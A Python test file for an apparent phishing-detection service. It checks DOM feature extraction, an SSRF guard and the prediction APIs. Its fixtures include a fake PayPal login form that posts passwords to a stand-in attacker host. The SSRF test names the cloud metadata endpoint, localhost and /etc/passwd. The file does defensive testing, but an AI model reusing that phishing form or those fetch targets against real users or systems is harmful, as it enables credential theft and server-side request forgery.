"""Tests for M2 DOM/HTML structural extraction, SSRF-safe HTML fetch, and V5 API integration."""

import asyncio
import os
import sys
import tempfile
import unittest
from unittest.mock import patch

_TMP_DIR = tempfile.mkdtemp(prefix="phishguard_m2_tests_")
os.environ["SCAN_LOG_PATH"] = os.path.join(_TMP_DIR, "scan_events.jsonl")
os.environ["ENRICHMENT_LIVE_NET"] = "0"

sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..")))
import app as pg_app  # noqa: E402
import dom_extractor  # noqa: E402
import enrichment  # noqa: E402
import fastapi_app  # noqa: E402
from fastapi.testclient import TestClient  # noqa: E402
from feature_extractor import FEATURE_COLUMNS, extract_features  # noqa: E402


class M2DomTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        pg_app.app.config["TESTING"] = True
        cls.flask_client = pg_app.app.test_client()
        cls.fastapi_client = TestClient(fastapi_app.app)

    def setUp(self):
        with pg_app._mem_cache._lock:
            pg_app._mem_cache._store.clear()
        pg_app.limiter.reset()
        os.environ.pop("API_KEYS", None)
        os.environ.pop("ADMIN_API_KEY", None)

    def test_extract_dom_features_phishing_kit_vs_clean_html(self):
        phish_html = """
        <html>
          <head>
            <title>PayPal Security Center — Verify Your Account</title>
            <link rel="icon" href="https://www.paypal.com/favicon.ico" />
          </head>
          <body>
            <form action="https://attacker-drop.xyz/collect.php" method="post">
              <input type="hidden" name="session" value="abc" />
              <input type="hidden" name="token" value="xyz" />
              <input type="password" name="pwd" />
            </form>
            <iframe src="https://cdn-other.top/frame.html"></iframe>
            <script src="https://cdn-other.top/app.js"></script>
            <img src="https://www.paypal.com/logo.png" />
          </body>
        </html>
        """
        feats = dom_extractor.extract_dom_features_from_html(
            phish_html,
            "https://secure-update-account.xyz/login",
        )
        self.assertEqual(feats["DOM_Form_Count"], 1.0)
        self.assertEqual(feats["DOM_Password_Input_Count"], 1.0)
        self.assertEqual(feats["DOM_Hidden_Input_Count"], 2.0)
        self.assertEqual(feats["DOM_Iframe_Count"], 1.0)
        self.assertEqual(feats["DOM_External_Form_Action"], 1.0)
        self.assertEqual(feats["DOM_External_Resource_Ratio"], 1.0)
        self.assertEqual(feats["DOM_Favicon_Mismatch"], 1.0)
        self.assertEqual(feats["DOM_Title_Brand_Mismatch"], 1.0)

        # Clean HTML with first-party icon, CDN icon with domain stem, and SVG title must not false-trigger
        clean_html = """
        <html>
          <head>
            <title>GitHub Engineering Blog</title>
            <link rel="icon" href="https://github.githubassets.com/favicons/favicon.svg" />
          </head>
          <body>
            <svg><title>PayPal Customer Logo</title></svg>
            <form action="/search" method="get">
              <input type="text" name="q" />
            </form>
            <script src="/assets/main.js"></script>
          </body>
        </html>
        """
        clean_feats = dom_extractor.extract_dom_features_from_html(
            clean_html,
            "https://github.com/blog",
        )
        self.assertEqual(clean_feats["DOM_Form_Count"], 1.0)
        self.assertEqual(clean_feats["DOM_Password_Input_Count"], 0.0)
        self.assertEqual(clean_feats["DOM_External_Form_Action"], 0.0)
        self.assertEqual(clean_feats["DOM_External_Resource_Ratio"], 0.0)
        self.assertEqual(clean_feats["DOM_Favicon_Mismatch"], 0.0)
        self.assertEqual(clean_feats["DOM_Title_Brand_Mismatch"], 0.0)

    def test_sanitize_dom_features_clamps_bounds(self):
        sanitized = dom_extractor.sanitize_dom_features({
            "DOM_Form_Count": 999,
            "DOM_Password_Input_Count": "2",
            "DOM_External_Resource_Ratio": 1.8,
            "DOM_Title_Brand_Mismatch": "bad",
        })
        self.assertEqual(sanitized["DOM_Form_Count"], 50.0)
        self.assertEqual(sanitized["DOM_Password_Input_Count"], 2.0)
        self.assertEqual(sanitized["DOM_External_Resource_Ratio"], 1.0)
        self.assertEqual(sanitized["DOM_Title_Brand_Mismatch"], -1.0)

    def test_ssrf_guard_blocks_private_dom_targets(self):
        self.assertFalse(asyncio.run(enrichment._is_public_fetch_target("http://127.0.0.1/admin")))
        self.assertFalse(asyncio.run(enrichment._is_public_fetch_target("http://169.254.169.254/latest/meta-data/")))
        self.assertFalse(asyncio.run(enrichment._is_public_fetch_target("file:///etc/passwd")))

    def test_predict_accepts_client_dom_features_in_flask_and_fastapi(self):
        ext_dom = {
            "DOM_Form_Count": 2,
            "DOM_Password_Input_Count": 1,
            "DOM_Hidden_Input_Count": 3,
            "DOM_Iframe_Count": 1,
            "DOM_External_Form_Action": 1,
            "DOM_External_Resource_Ratio": 0.75,
            "DOM_Favicon_Mismatch": 1,
            "DOM_Title_Brand_Mismatch": 1,
        }
        r_flask = self.flask_client.post(
            "/predict",
            json={"url": "https://neutral-app-sample.org/auth", "dom_features": ext_dom},
        )
        self.assertEqual(r_flask.status_code, 200)
        d_flask = r_flask.get_json()
        self.assertEqual(d_flask["version"], "v5")
        self.assertEqual(len(d_flask["feature_values"]), len(FEATURE_COLUMNS))
        self.assertEqual(d_flask["feature_values"]["DOM_Password_Input_Count"], 1.0)
        self.assertEqual(d_flask["feature_values"]["DOM_Title_Brand_Mismatch"], 1.0)
        self.assertEqual(d_flask["threat_intel"]["dom_source"], "extension")

        r_fast = self.fastapi_client.post(
            "/predict",
            json={"url": "https://neutral-app-sample-2.org/auth", "dom_features": ext_dom},
        )
        self.assertEqual(r_fast.status_code, 200)
        d_fast = r_fast.json()
        self.assertEqual(d_fast["version"], "v5")
        self.assertEqual(d_fast["threat_intel"]["dom_source"], "extension")
        self.assertEqual(d_fast["feature_values"]["DOM_Favicon_Mismatch"], 1.0)

        # Reject invalid non-dict dom_features
        bad = self.flask_client.post(
            "/predict",
            json={"url": "https://neutral-app-sample.org/auth", "dom_features": ["invalid"]},
        )
        self.assertEqual(bad.status_code, 400)


if __name__ == "__main__":
    unittest.main(verbosity=2)
